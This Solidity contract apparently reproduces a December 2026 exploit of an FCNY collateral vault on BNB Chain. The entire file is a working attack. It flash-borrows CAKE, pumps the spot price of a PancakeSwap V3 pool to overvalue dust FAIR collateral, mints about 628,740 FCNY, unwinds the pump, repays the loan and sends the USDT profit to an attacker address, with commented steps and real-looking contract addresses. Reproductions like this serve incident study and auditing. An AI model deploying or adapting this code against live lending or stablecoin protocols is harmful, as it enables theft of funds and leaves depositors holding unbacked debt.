// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.27;

// Playground reproduction of the 2026-12-16 FCNY incident (BNB Chain).
// Same calls as the Foundry suite, with no cheats in the contract: a 2000 CAKE PancakeSwap V3
// flash loan supplies the working capital, and the only pre-seed is a sub-cent CAKE dust for the
// phase-1 collateral buy (dealt by the recorder in setup, exactly as the Foundry suite deals it).
//
// The FCNY collateral vault prices deposited FAIR from the LIVE slot0 spot of the CAKE/FAIR
// PancakeSwap V3 pool (no TWAP, no deviation guard on the collateral leg). 0.0000881 FAIR supports
// < 1 FCNY at the honest spot; a CAKE-funded swap that pushes the pool spot makes the SAME dust
// report a mint capacity of >= 630,000 FCNY. The vault enforces a 5-second deposit->mint delay, so
// the attack is two transactions: deposit() first, then (after the recorder advances the clock)
// run() does the single-tx manipulation. mint 628,740 FCNY, sell the FAIR back so the price reverts,
// and the vault is left holding 628,740 FCNY of debt backed by cents of FAIR - the bad debt.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

interface IV3Pool {
    function swap(
        address recipient,
        bool zeroForOne,
        int256 amountSpecified,
        uint160 sqrtPriceLimitX96,
        bytes calldata data
    ) external returns (int256 amount0, int256 amount1);
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
    function token0() external view returns (address);
    function token1() external view returns (address);
}

interface IFCNYVault {
    function depositCollateral(address token, uint256 amount) external;
    function mintFCNY(uint256 amount) external;
    function maxMintable(address user) external view returns (uint256);
}

contract Exploit {
    address constant ATTACKER = 0x1111111111111111111111111111111111111111;

    IFCNYVault constant VAULT = IFCNYVault(0x1100A68cf17C6cf8Ebc7699836B1b2Bf0cdD9999);
    address constant FAIR_POOL = 0xD45ACD0308552bb426dc44a5aA45c7332D676488; // CAKE/FAIR V3, token0 CAKE, token1 FAIR
    address constant FLASH_POOL = 0xAfB2Da14056725E3BA3a30dD846B6BBbd7886c56; // CAKE/WBNB V3, token0 CAKE
    address constant CAKE_FCNY = 0x949487233F86e0f71f64bf6e80147a974fe2d6cb; // CAKE/FCNY V3, token0 CAKE, token1 FCNY
    address constant CAKE_WBNB = 0x133B3D95bAD5405d14d53473671200e9342896BF; // CAKE/WBNB V3, token0 CAKE, token1 WBNB
    address constant WBNB_USDT = 0x6fe9E9de56356F7eDBfcBB29FAB7cd69471a4869; // USDT/WBNB V3, token0 USDT, token1 WBNB

    address constant CAKE = 0x0E09FaBB73Bd3Ade0a17ECC321fD13a19e81cE82;
    address constant FAIR = 0xCAc6D8EC6D05fBCb7065edcfb7897a1633993876;
    address constant FCNY = 0x87f21bC498337e457C16FA5F89143f8367C34444;
    address constant WBNB_ADDR = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
    address constant USDT_ADDR = 0x55d398326f99059fF775485246999027B3197955;

    uint256 constant FLASH_CAKE = 2000 ether; // CAKE flash-borrowed from the CAKE/WBNB pool
    uint256 constant MINT_1 = 300_000 ether;
    uint256 constant MINT_2 = 300_000 ether;
    uint256 constant MINT_3 = 30_000 ether;
    uint256 constant DEPOSIT_FAIR = 88_150_027_578_242; // 0.0000881 FAIR

    uint160 constant MIN_SQRT = 4_295_128_741;
    uint160 constant MAX_SQRT = 1_461_446_703_485_210_103_287_273_052_203_988_822_378_723_970_341;
    uint160 constant PUMP_LIMIT = 80_000_000_000_000_000_000; // on-chain target spot after the pump

    // Phase 1 (recorder calls this first, before advancing the clock): buy the dust FAIR with the
    // sub-cent CAKE seed and deposit it as collateral into the then-empty FAIR cap.
    function deposit() external payable {
        _v3SwapExactOut(FAIR_POOL, true, DEPOSIT_FAIR, PUMP_LIMIT); // CAKE(token0) -> exact FAIR out
        IERC20(FAIR).approve(address(VAULT), DEPOSIT_FAIR);
        VAULT.depositCollateral(FAIR, DEPOSIT_FAIR);
    }

    // Phase 2 entry: borrow 2000 CAKE flash from the real CAKE/WBNB V3 pool; everything runs in the
    // callback. After the loan is repaid, convert the residual CAKE profit to USDT and pay the attacker.
    function run() external payable {
        IV3Pool(FLASH_POOL).flash(address(this), FLASH_CAKE, 0, "");
        _settle();
    }

    function pancakeV3FlashCallback(uint256 fee0, uint256, bytes calldata) external {
        require(msg.sender == FLASH_POOL, "flash sender");
        uint256 repay = FLASH_CAKE + fee0; // 2000 + 1 CAKE

        // Pump: swap CAKE -> FAIR on the real price pool, pushing slot0 to the on-chain target spot.
        // The dust FAIR collateral deposited in phase 1 is now revalued hugely for the mint.
        _v3SwapExactIn(FAIR_POOL, true, FLASH_CAKE, PUMP_LIMIT); // CAKE(token0) -> FAIR(token1)
        VAULT.maxMintable(address(this)); // capacity at the pumped spot (for trace visibility)

        // Mint FCNY against the manipulated collateral valuation, through the real public path (3 calls,
        // each under the per-tx USD cap). This is the over-mint: 628,740 FCNY net of the 0.2% fee.
        VAULT.mintFCNY(MINT_1);
        VAULT.mintFCNY(MINT_2);
        VAULT.mintFCNY(MINT_3);

        // Unwind the pump: sell the bought FAIR back. Price reverts; the deposited dust stays locked,
        // now backing 628,740 FCNY of debt (the bad debt).
        _v3SwapExactIn(FAIR_POOL, false, IERC20(FAIR).balanceOf(address(this)), MAX_SQRT); // FAIR -> CAKE

        // Sell FCNY -> CAKE on the real CAKE/FCNY pool to cover the flash repayment (surplus is profit).
        _v3SwapExactIn(CAKE_FCNY, false, IERC20(FCNY).balanceOf(address(this)), MAX_SQRT); // FCNY -> CAKE

        // Repay the flash loan in full.
        require(IERC20(CAKE).balanceOf(address(this)) >= repay, "cannot repay flash");
        IERC20(CAKE).transfer(FLASH_POOL, repay);
    }

    // Convert the residual CAKE profit to USDT (CAKE -> WBNB -> USDT) and hand it to the attacker EOA.
    function _settle() internal {
        uint256 cake = IERC20(CAKE).balanceOf(address(this));
        if (cake > 0) {
            _v3SwapExactIn(CAKE_WBNB, true, cake, MIN_SQRT); // CAKE(token0) -> WBNB(token1)
            uint256 wbnb = IERC20(WBNB_ADDR).balanceOf(address(this));
            if (wbnb > 0) _v3SwapExactIn(WBNB_USDT, false, wbnb, MAX_SQRT); // WBNB(token1) -> USDT(token0)
        }
        IERC20(USDT_ADDR).transfer(ATTACKER, IERC20(USDT_ADDR).balanceOf(address(this)));
    }

    function _v3SwapExactIn(address pool, bool zeroForOne, uint256 amountIn, uint160 limit) internal {
        if (amountIn == 0) return;
        IV3Pool(pool).swap(address(this), zeroForOne, int256(amountIn), limit, "");
    }

    function _v3SwapExactOut(address pool, bool zeroForOne, uint256 amountOut, uint160 limit) internal {
        IV3Pool(pool).swap(address(this), zeroForOne, -int256(amountOut), limit, "");
    }

    function uniswapV3SwapCallback(int256 amount0, int256 amount1, bytes calldata) external {
        _pay(amount0, amount1);
    }

    function pancakeV3SwapCallback(int256 amount0, int256 amount1, bytes calldata) external {
        _pay(amount0, amount1);
    }

    function _pay(int256 amount0, int256 amount1) internal {
        if (amount0 > 0) IERC20(IV3Pool(msg.sender).token0()).transfer(msg.sender, uint256(amount0));
        if (amount1 > 0) IERC20(IV3Pool(msg.sender).token1()).transfer(msg.sender, uint256(amount1));
    }
}
